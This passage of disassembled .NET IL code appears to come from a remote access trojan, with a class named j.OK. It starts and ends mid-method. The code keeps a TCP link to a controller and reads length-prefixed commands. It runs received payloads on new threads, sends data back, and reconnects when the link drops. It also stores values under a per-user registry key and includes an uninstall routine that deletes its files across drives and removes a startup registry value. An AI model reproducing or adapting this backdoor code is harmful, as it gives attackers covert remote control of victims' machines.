    IL_0016:  brfalse    IL_0252

    IL_001b:  ldc.i4.m1
    IL_001c:  conv.i8
    IL_001d:  stloc.1
    IL_001e:  ldc.i4.0
    IL_001f:  stloc.2
    .try
    {
      IL_0020:  nop
      IL_0021:  nop
      IL_0022:  ldloc.2
      IL_0023:  ldc.i4.1
      IL_0024:  add.ovf
      IL_0025:  stloc.2
      IL_0026:  ldloc.2
      IL_0027:  ldc.i4.s   10
      IL_0029:  ceq
      IL_002b:  stloc.3
      IL_002c:  ldloc.3
      IL_002d:  brfalse.s  IL_0039

      IL_002f:  ldc.i4.0
      IL_0030:  stloc.2
      IL_0031:  ldc.i4.1
      IL_0032:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_0037:  nop
      IL_0038:  nop
      IL_0039:  nop
      IL_003a:  ldsfld     bool j.OK::Cn
      IL_003f:  ldc.i4.0
      IL_0040:  ceq
      IL_0042:  stloc.s    V_4
      IL_0044:  ldloc.s    V_4
      IL_0046:  brfalse.s  IL_004d

      IL_0048:  leave      IL_0253

      IL_004d:  nop
      IL_004e:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_0053:  callvirt   instance int32 [System]System.Net.Sockets.TcpClient::get_Available()
      IL_0058:  ldc.i4.1
      IL_0059:  clt
      IL_005b:  stloc.s    V_5
      IL_005d:  ldloc.s    V_5
      IL_005f:  brfalse.s  IL_0074

      IL_0061:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_0066:  callvirt   instance class [System]System.Net.Sockets.Socket [System]System.Net.Sockets.TcpClient::get_Client()
      IL_006b:  ldc.i4.m1
      IL_006c:  ldc.i4.0
      IL_006d:  callvirt   instance bool [System]System.Net.Sockets.Socket::Poll(int32,
                                                                                 valuetype [System]System.Net.Sockets.SelectMode)
      IL_0072:  pop
      IL_0073:  nop
      IL_0074:  nop
      IL_0075:  nop
      IL_0076:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_007b:  callvirt   instance int32 [System]System.Net.Sockets.TcpClient::get_Available()
      IL_0080:  ldc.i4.0
      IL_0081:  cgt
      IL_0083:  stloc.s    V_6
      IL_0085:  ldloc.s    V_6
      IL_0087:  brfalse    IL_022b

      IL_008c:  ldloc.1
      IL_008d:  ldc.i4.m1
      IL_008e:  conv.i8
      IL_008f:  ceq
      IL_0091:  stloc.s    V_9
      IL_0093:  ldloc.s    V_9
      IL_0095:  brfalse    IL_0144

      IL_009a:  ldstr      ""
      IL_009f:  stloc.s    str
      IL_00a1:  br         IL_013c

      IL_00a6:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_00ab:  callvirt   instance class [System]System.Net.Sockets.NetworkStream [System]System.Net.Sockets.TcpClient::GetStream()
      IL_00b0:  callvirt   instance int32 [mscorlib]System.IO.Stream::ReadByte()
      IL_00b5:  stloc.s    charCode
      IL_00b7:  nop
      IL_00b8:  ldloc.s    charCode
      IL_00ba:  ldc.i4.m1
      IL_00bb:  beq.s      IL_00c5

      IL_00bd:  br.s       IL_00bf

      IL_00bf:  ldloc.s    charCode
      IL_00c1:  brfalse.s  IL_00cb

      IL_00c3:  br.s       IL_0117

      IL_00c5:  nop
      IL_00c6:  leave      IL_0253

      IL_00cb:  nop
      IL_00cc:  ldloc.s    str
      IL_00ce:  call       int64 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToLong(string)
      IL_00d3:  stloc.1
      IL_00d4:  ldstr      ""
      IL_00d9:  stloc.s    str
      IL_00db:  ldloc.1
      IL_00dc:  ldc.i4.0
      IL_00dd:  conv.i8
      IL_00de:  ceq
      IL_00e0:  stloc.s    V_12
      IL_00e2:  ldloc.s    V_12
      IL_00e4:  brfalse.s  IL_00f5

      IL_00e6:  ldstr      ""
      IL_00eb:  call       bool j.OK::Send(string)
      IL_00f0:  pop
      IL_00f1:  ldc.i4.m1
      IL_00f2:  conv.i8
      IL_00f3:  stloc.1
      IL_00f4:  nop
      IL_00f5:  nop
      IL_00f6:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_00fb:  callvirt   instance int32 [System]System.Net.Sockets.TcpClient::get_Available()
      IL_0100:  ldc.i4.0
      IL_0101:  cgt
      IL_0103:  ldc.i4.0
      IL_0104:  ceq
      IL_0106:  stloc.s    V_13
      IL_0108:  ldloc.s    V_13
      IL_010a:  brfalse.s  IL_0111

      IL_010c:  br         IL_0021

      IL_0111:  nop
      IL_0112:  br         IL_0075

      IL_0117:  nop
      IL_0118:  ldloc.s    str
      IL_011a:  ldloc.s    charCode
      IL_011c:  call       char [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::ChrW(int32)
      IL_0121:  stloc.s    V_14
      IL_0123:  ldloca.s   V_14
      IL_0125:  call       instance string [mscorlib]System.Char::ToString()
      IL_012a:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToInteger(string)
      IL_012f:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(int32)
      IL_0134:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0139:  stloc.s    str
      IL_013b:  nop
      IL_013c:  ldc.i4.1
      IL_013d:  stloc.s    V_15
      IL_013f:  br         IL_00a6

      IL_0144:  nop
      IL_0145:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_014a:  callvirt   instance int32 [System]System.Net.Sockets.TcpClient::get_Available()
      IL_014f:  ldc.i4.1
      IL_0150:  add.ovf
      IL_0151:  ldc.i4.1
      IL_0152:  sub.ovf
      IL_0153:  ldc.i4.1
      IL_0154:  add.ovf
      IL_0155:  newarr     [mscorlib]System.Byte
      IL_015a:  stsfld     uint8[] j.OK::b
      IL_015f:  ldloc.1
      IL_0160:  ldsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
      IL_0165:  callvirt   instance int64 [mscorlib]System.IO.MemoryStream::get_Length()
      IL_016a:  sub.ovf
      IL_016b:  stloc.s    num5
      IL_016d:  ldsfld     uint8[] j.OK::b
      IL_0172:  ldlen
      IL_0173:  conv.i4
      IL_0174:  conv.i8
      IL_0175:  ldloc.s    num5
      IL_0177:  cgt
      IL_0179:  stloc.s    V_16
      IL_017b:  ldloc.s    V_16
      IL_017d:  brfalse.s  IL_0196

      IL_017f:  ldloc.s    num5
      IL_0181:  ldc.i4.1
      IL_0182:  conv.i8
      IL_0183:  sub.ovf
      IL_0184:  conv.ovf.i4
      IL_0185:  ldc.i4.1
      IL_0186:  add.ovf
      IL_0187:  ldc.i4.1
      IL_0188:  sub.ovf
      IL_0189:  ldc.i4.1
      IL_018a:  add.ovf
      IL_018b:  newarr     [mscorlib]System.Byte
      IL_0190:  stsfld     uint8[] j.OK::b
      IL_0195:  nop
      IL_0196:  nop
      IL_0197:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
      IL_019c:  callvirt   instance class [System]System.Net.Sockets.Socket [System]System.Net.Sockets.TcpClient::get_Client()
      IL_01a1:  ldsfld     uint8[] j.OK::b
      IL_01a6:  ldc.i4.0
      IL_01a7:  ldsfld     uint8[] j.OK::b
      IL_01ac:  ldlen
      IL_01ad:  conv.i4
      IL_01ae:  ldc.i4.0
      IL_01af:  callvirt   instance int32 [System]System.Net.Sockets.Socket::Receive(uint8[],
                                                                                     int32,
                                                                                     int32,
                                                                                     valuetype [System]System.Net.Sockets.SocketFlags)
      IL_01b4:  stloc.s    count
      IL_01b6:  ldsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
      IL_01bb:  ldsfld     uint8[] j.OK::b
      IL_01c0:  ldc.i4.0
      IL_01c1:  ldloc.s    count
      IL_01c3:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                 int32,
                                                                                 int32)
      IL_01c8:  nop
      IL_01c9:  ldsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
      IL_01ce:  callvirt   instance int64 [mscorlib]System.IO.MemoryStream::get_Length()
      IL_01d3:  ldloc.1
      IL_01d4:  ceq
      IL_01d6:  stloc.s    V_17
      IL_01d8:  ldloc.s    V_17
      IL_01da:  brfalse.s  IL_0225

      IL_01dc:  ldc.i4.m1
      IL_01dd:  conv.i8
      IL_01de:  stloc.1
      IL_01df:  ldnull
      IL_01e0:  ldftn      void j.OK::_Lambda__1(object)
      IL_01e6:  newobj     instance void [mscorlib]System.Threading.ParameterizedThreadStart::.ctor(object,
                                                                                                    native int)
      IL_01eb:  ldc.i4.1
      IL_01ec:  newobj     instance void [mscorlib]System.Threading.Thread::.ctor(class [mscorlib]System.Threading.ParameterizedThreadStart,
                                                                                  int32)
      IL_01f1:  stloc.s    thread
      IL_01f3:  ldloc.s    thread
      IL_01f5:  ldsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
      IL_01fa:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
      IL_01ff:  callvirt   instance void [mscorlib]System.Threading.Thread::Start(object)
      IL_0204:  nop
      IL_0205:  ldloc.s    thread
      IL_0207:  ldc.i4.s   100
      IL_0209:  callvirt   instance bool [mscorlib]System.Threading.Thread::Join(int32)
      IL_020e:  pop
      IL_020f:  ldsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
      IL_0214:  callvirt   instance void [mscorlib]System.IO.Stream::Dispose()
      IL_0219:  nop
      IL_021a:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
      IL_021f:  stsfld     class [mscorlib]System.IO.MemoryStream j.OK::MeM
      IL_0224:  nop
      IL_0225:  nop
      IL_0226:  br         IL_0021

      IL_022b:  nop
      IL_022c:  leave.s    IL_0250

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_022e:  dup
      IL_022f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0234:  stloc.s    exception1
      IL_0236:  nop
      IL_0237:  ldloc.s    exception1
      IL_0239:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_023e:  nop
      IL_023f:  ldloc.s    exception1
      IL_0241:  stloc.s    exception
      IL_0243:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0248:  nop
      IL_0249:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_024e:  leave.s    IL_0250

    }  // end handler
    IL_0250:  nop
    IL_0251:  nop
    IL_0252:  nop
    IL_0253:  nop
    .try
    {
      IL_0254:  nop
      IL_0255:  ldsfld     object j.OK::PLG
      IL_025a:  ldnull
      IL_025b:  cgt.un
      IL_025d:  stloc.s    V_21
      IL_025f:  ldloc.s    V_21
      IL_0261:  brfalse.s  IL_028a

      IL_0263:  ldsfld     object j.OK::PLG
      IL_0268:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_026d:  ldnull
      IL_026e:  ldstr      "clear"
      IL_0273:  ldc.i4.0
      IL_0274:  newarr     [mscorlib]System.Object
      IL_0279:  ldnull
      IL_027a:  ldnull
      IL_027b:  ldnull
      IL_027c:  ldc.i4.1
      IL_027d:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                         class [mscorlib]System.Type,
                                                                                                                         string,
                                                                                                                         object[],
                                                                                                                         string[],
                                                                                                                         class [mscorlib]System.Type[],
                                                                                                                         bool[],
                                                                                                                         bool)
      IL_0282:  pop
      IL_0283:  ldnull
      IL_0284:  stsfld     object j.OK::PLG
      IL_0289:  nop
      IL_028a:  nop
      IL_028b:  leave.s    IL_02af

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_028d:  dup
      IL_028e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0293:  stloc.s    exception3
      IL_0295:  nop
      IL_0296:  ldloc.s    exception3
      IL_0298:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_029d:  nop
      IL_029e:  ldloc.s    exception3
      IL_02a0:  stloc.s    exception2
      IL_02a2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_02a7:  nop
      IL_02a8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_02ad:  leave.s    IL_02af

    }  // end handler
    IL_02af:  nop
    IL_02b0:  ldc.i4.0
    IL_02b1:  stsfld     bool j.OK::Cn
    IL_02b6:  call       bool j.OK::connect()
    IL_02bb:  ldc.i4.0
    IL_02bc:  ceq
    IL_02be:  stloc.s    V_24
    IL_02c0:  ldloc.s    V_24
    IL_02c2:  brfalse.s  IL_02c6

    IL_02c4:  br.s       IL_0253

    IL_02c6:  nop
    IL_02c7:  ldc.i4.1
    IL_02c8:  stsfld     bool j.OK::Cn
    IL_02cd:  br         IL_0001
  } // end of method OK::RC

  .method public static uint8[]  SB(string& S) cil managed
  {
    // Code size       18 (0x12)
    .maxstack  2
    .locals init ([0] uint8[] SB)
    IL_0000:  nop
    IL_0001:  call       class [mscorlib]System.Text.Encoding [mscorlib]System.Text.Encoding::get_UTF8()
    IL_0006:  ldarg.0
    IL_0007:  ldind.ref
    IL_0008:  callvirt   instance uint8[] [mscorlib]System.Text.Encoding::GetBytes(string)
    IL_000d:  stloc.0
    IL_000e:  br.s       IL_0010

    IL_0010:  ldloc.0
    IL_0011:  ret
  } // end of method OK::SB

  .method public static bool  Send(string S) cil managed
  {
    // Code size       18 (0x12)
    .maxstack  1
    .locals init ([0] bool Send)
    IL_0000:  nop
    IL_0001:  ldarga.s   S
    IL_0003:  call       uint8[] j.OK::SB(string&)
    IL_0008:  call       bool j.OK::Sendb(uint8[])
    IL_000d:  stloc.0
    IL_000e:  br.s       IL_0010

    IL_0010:  ldloc.0
    IL_0011:  ret
  } // end of method OK::Send

  .method public static bool  Sendb(uint8[] b) cil managed
  {
    // Code size       288 (0x120)
    .maxstack  5
    .locals init ([0] bool Sendb,
             [1] bool V_1,
             [2] class [mscorlib]System.IO.FileInfo lO,
             [3] object V_3,
             [4] class [mscorlib]System.IO.MemoryStream 'stream',
             [5] int32 length,
             [6] uint8[] buffer,
             [7] bool V_7,
             [8] string V_8,
             [9] class [mscorlib]System.Exception exception1,
             [10] class [mscorlib]System.Exception exception,
             [11] bool V_11,
             [12] class [mscorlib]System.Exception exception3,
             [13] class [mscorlib]System.Exception exception2)
    IL_0000:  nop
    IL_0001:  ldsfld     bool j.OK::Cn
    IL_0006:  ldc.i4.0
    IL_0007:  ceq
    IL_0009:  stloc.1
    IL_000a:  ldloc.1
    IL_000b:  brfalse.s  IL_0014

    IL_000d:  ldc.i4.0
    IL_000e:  stloc.0
    IL_000f:  br         IL_011e

    IL_0014:  nop
    .try
    {
      IL_0015:  nop
      IL_0016:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_001b:  stloc.2
      IL_001c:  nop
      IL_001d:  ldloc.2
      IL_001e:  stloc.3
      IL_001f:  ldloc.3
      IL_0020:  call       void [mscorlib]System.Threading.Monitor::Enter(object)
      IL_0025:  nop
      .try
      {
        IL_0026:  ldsfld     bool j.OK::Cn
        IL_002b:  ldc.i4.0
        IL_002c:  ceq
        IL_002e:  stloc.s    V_7
        IL_0030:  ldloc.s    V_7
        IL_0032:  brfalse.s  IL_003b

        IL_0034:  ldc.i4.0
        IL_0035:  stloc.0
        IL_0036:  leave      IL_011e

        IL_003b:  nop
        IL_003c:  newobj     instance void [mscorlib]System.IO.MemoryStream::.ctor()
        IL_0041:  stloc.s    'stream'
        IL_0043:  ldarg.0
        IL_0044:  ldlen
        IL_0045:  conv.i4
        IL_0046:  stloc.s    length
        IL_0048:  ldloca.s   length
        IL_004a:  call       instance string [mscorlib]System.Int32::ToString()
        IL_004f:  ldstr      bytearray (00 00 ) 
        IL_0054:  call       string [mscorlib]System.String::Concat(string,
                                                                    string)
        IL_0059:  stloc.s    V_8
        IL_005b:  ldloca.s   V_8
        IL_005d:  call       uint8[] j.OK::SB(string&)
        IL_0062:  stloc.s    buffer
        IL_0064:  ldloc.s    'stream'
        IL_0066:  ldloc.s    buffer
        IL_0068:  ldc.i4.0
        IL_0069:  ldloc.s    buffer
        IL_006b:  ldlen
        IL_006c:  conv.i4
        IL_006d:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                   int32,
                                                                                   int32)
        IL_0072:  nop
        IL_0073:  ldloc.s    'stream'
        IL_0075:  ldarg.0
        IL_0076:  ldc.i4.0
        IL_0077:  ldarg.0
        IL_0078:  ldlen
        IL_0079:  conv.i4
        IL_007a:  callvirt   instance void [mscorlib]System.IO.MemoryStream::Write(uint8[],
                                                                                   int32,
                                                                                   int32)
        IL_007f:  nop
        IL_0080:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_0085:  callvirt   instance class [System]System.Net.Sockets.Socket [System]System.Net.Sockets.TcpClient::get_Client()
        IL_008a:  ldloc.s    'stream'
        IL_008c:  callvirt   instance uint8[] [mscorlib]System.IO.MemoryStream::ToArray()
        IL_0091:  ldc.i4.0
        IL_0092:  ldloc.s    'stream'
        IL_0094:  callvirt   instance int64 [mscorlib]System.IO.MemoryStream::get_Length()
        IL_0099:  conv.ovf.i4
        IL_009a:  ldc.i4.0
        IL_009b:  callvirt   instance int32 [System]System.Net.Sockets.Socket::Send(uint8[],
                                                                                    int32,
                                                                                    int32,
                                                                                    valuetype [System]System.Net.Sockets.SocketFlags)
        IL_00a0:  pop
        IL_00a1:  leave.s    IL_00ac

      }  // end .try
      finally
      {
        IL_00a3:  ldloc.3
        IL_00a4:  call       void [mscorlib]System.Threading.Monitor::Exit(object)
        IL_00a9:  nop
        IL_00aa:  nop
        IL_00ab:  endfinally
      }  // end handler
      IL_00ac:  nop
      IL_00ad:  leave.s    IL_0115

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00af:  dup
      IL_00b0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00b5:  stloc.s    exception1
      IL_00b7:  nop
      IL_00b8:  ldloc.s    exception1
      IL_00ba:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00bf:  nop
      IL_00c0:  ldloc.s    exception1
      IL_00c2:  stloc.s    exception
      .try
      {
        IL_00c4:  nop
        IL_00c5:  ldsfld     bool j.OK::Cn
        IL_00ca:  stloc.s    V_11
        IL_00cc:  ldloc.s    V_11
        IL_00ce:  brfalse.s  IL_00e2

        IL_00d0:  ldc.i4.0
        IL_00d1:  stsfld     bool j.OK::Cn
        IL_00d6:  ldsfld     class [System]System.Net.Sockets.TcpClient j.OK::C
        IL_00db:  callvirt   instance void [System]System.Net.Sockets.TcpClient::Close()
        IL_00e0:  nop
        IL_00e1:  nop
        IL_00e2:  nop
        IL_00e3:  leave.s    IL_0107

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_00e5:  dup
        IL_00e6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_00eb:  stloc.s    exception3
        IL_00ed:  nop
        IL_00ee:  ldloc.s    exception3
        IL_00f0:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_00f5:  nop
        IL_00f6:  ldloc.s    exception3
        IL_00f8:  stloc.s    exception2
        IL_00fa:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_00ff:  nop
        IL_0100:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0105:  leave.s    IL_0107

      }  // end handler
      IL_0107:  nop
      IL_0108:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_010d:  nop
      IL_010e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0113:  leave.s    IL_0115

    }  // end handler
    IL_0115:  nop
    IL_0116:  ldsfld     bool j.OK::Cn
    IL_011b:  stloc.0
    IL_011c:  br.s       IL_011e

    IL_011e:  ldloc.0
    IL_011f:  ret
  } // end of method OK::Sendb

  .method public static bool  STV(string n,
                                  object t,
                                  valuetype [mscorlib]Microsoft.Win32.RegistryValueKind typ) cil managed
  {
    // Code size       99 (0x63)
    .maxstack  4
    .locals init ([0] bool STV,
             [1] bool flag,
             [2] class [mscorlib]System.Exception exception1,
             [3] class [mscorlib]System.Exception exception)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_0007:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_000c:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_0011:  ldstr      "Software\\"
      IL_0016:  ldsfld     string j.OK::RG
      IL_001b:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0020:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::CreateSubKey(string)
      IL_0025:  ldarg.0
      IL_0026:  ldarg.1
      IL_0027:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_002c:  call       object [mscorlib]System.Runtime.CompilerServices.RuntimeHelpers::GetObjectValue(object)
      IL_0031:  ldarg.2
      IL_0032:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::SetValue(string,
                                                                                         object,
                                                                                         valuetype [mscorlib]Microsoft.Win32.RegistryValueKind)
      IL_0037:  nop
      IL_0038:  ldc.i4.1
      IL_0039:  stloc.1
      IL_003a:  leave.s    IL_005c

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_003c:  dup
      IL_003d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0042:  stloc.2
      IL_0043:  nop
      IL_0044:  ldloc.2
      IL_0045:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_004a:  nop
      IL_004b:  ldloc.2
      IL_004c:  stloc.3
      IL_004d:  ldc.i4.0
      IL_004e:  stloc.1
      IL_004f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0054:  nop
      IL_0055:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_005a:  leave.s    IL_005c

    }  // end handler
    IL_005c:  nop
    IL_005d:  ldloc.1
    IL_005e:  stloc.0
    IL_005f:  br.s       IL_0061

    IL_0061:  ldloc.0
    IL_0062:  ret
  } // end of method OK::STV

  .method public static void  UNS() cil managed noinlining nooptimization
  {
    // Code size       607 (0x25f)
    .maxstack  4
    .locals init ([0] string drivers,
             [1] string[] driver,
             [2] string[] V_2,
             [3] int32 V_3,
             [4] bool V_4,
             [5] bool V_5,
             [6] class [mscorlib]System.Exception exception1,
             [7] class [mscorlib]System.Exception exception,
             [8] class [mscorlib]System.Exception exception7,
             [9] class [mscorlib]System.Exception exception2,
             [10] string newRG,
             [11] bool V_11,
             [12] class [mscorlib]System.Exception exception9,
             [13] class [mscorlib]System.Exception exception4,
             [14] class [mscorlib]System.Exception exception10,
             [15] class [mscorlib]System.Exception exception5,
             [16] class [mscorlib]System.Exception exception11,
             [17] class [mscorlib]System.Exception exception6)
    IL_0000:  nop
    IL_0001:  call       class My.MyComputer My.MyProject::get_Computer()
    IL_0006:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_FileSystem()
    IL_000b:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.SpecialDirectoriesProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy::get_SpecialDirectories()
    IL_0010:  callvirt   instance string [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.SpecialDirectoriesProxy::get_ProgramFiles()
    IL_0015:  stloc.0
    IL_0016:  call       string[] [mscorlib]System.IO.Directory::GetLogicalDrives()
    IL_001b:  stloc.1
    IL_001c:  ldloc.1
    IL_001d:  stloc.2
    IL_001e:  ldc.i4.0
    IL_001f:  stloc.3
    IL_0020:  br.s       IL_0065

    IL_0022:  ldloc.2
    IL_0023:  ldloc.3
    IL_0024:  ldelem.ref
    IL_0025:  stloc.0
    .try
    {
      IL_0026:  nop
      IL_0027:  ldloc.0
      IL_0028:  ldsfld     string j.OK::RG
      IL_002d:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0032:  call       bool [mscorlib]System.IO.File::Exists(string)
      IL_0037:  stloc.s    V_4
      IL_0039:  ldloc.s    V_4
      IL_003b:  brfalse.s  IL_004f

      IL_003d:  ldloc.0
      IL_003e:  ldsfld     string j.OK::RG
      IL_0043:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0048:  call       void [mscorlib]System.IO.File::Delete(string)
      IL_004d:  nop
      IL_004e:  nop
      IL_004f:  nop
      IL_0050:  leave.s    IL_005f

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0052:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0057:  nop
      IL_0058:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_005d:  leave.s    IL_005f

    }  // end handler
    IL_005f:  nop
    IL_0060:  nop
    IL_0061:  ldloc.3
    IL_0062:  ldc.i4.1
    IL_0063:  add.ovf
    IL_0064:  stloc.3
    IL_0065:  ldloc.3
    IL_0066:  ldloc.2
    IL_0067:  ldlen
    IL_0068:  conv.i4
    IL_0069:  clt
    IL_006b:  stloc.s    V_5
    IL_006d:  ldloc.s    V_5
    IL_006f:  brtrue.s   IL_0022

    IL_0071:  ldc.i4.0
    IL_0072:  call       void j.OK::pr(int32)
    IL_0077:  nop
    IL_0078:  ldc.i4.0
    IL_0079:  stsfld     bool j.OK::Isu
    .try
    {
      IL_007e:  nop
      IL_007f:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_0084:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_0089:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_008e:  ldsfld     string j.OK::sf
      IL_0093:  ldc.i4.1
      IL_0094:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_0099:  ldsfld     string j.OK::RG
      IL_009e:  ldc.i4.0
      IL_009f:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::DeleteValue(string,
                                                                                            bool)
      IL_00a4:  nop
      IL_00a5:  leave.s    IL_00c9

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00a7:  dup
      IL_00a8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00ad:  stloc.s    exception1
      IL_00af:  nop
      IL_00b0:  ldloc.s    exception1
      IL_00b2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00b7:  nop
      IL_00b8:  ldloc.s    exception1
      IL_00ba:  stloc.s    exception
      IL_00bc:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00c1:  nop
      IL_00c2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00c7:  leave.s    IL_00c9

    }  // end handler
    IL_00c9:  nop
    .try
    {
      IL_00ca:  nop
      IL_00cb:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_00d0:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_00d5:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_LocalMachine()
      IL_00da:  ldsfld     string j.OK::sf
      IL_00df:  ldc.i4.1
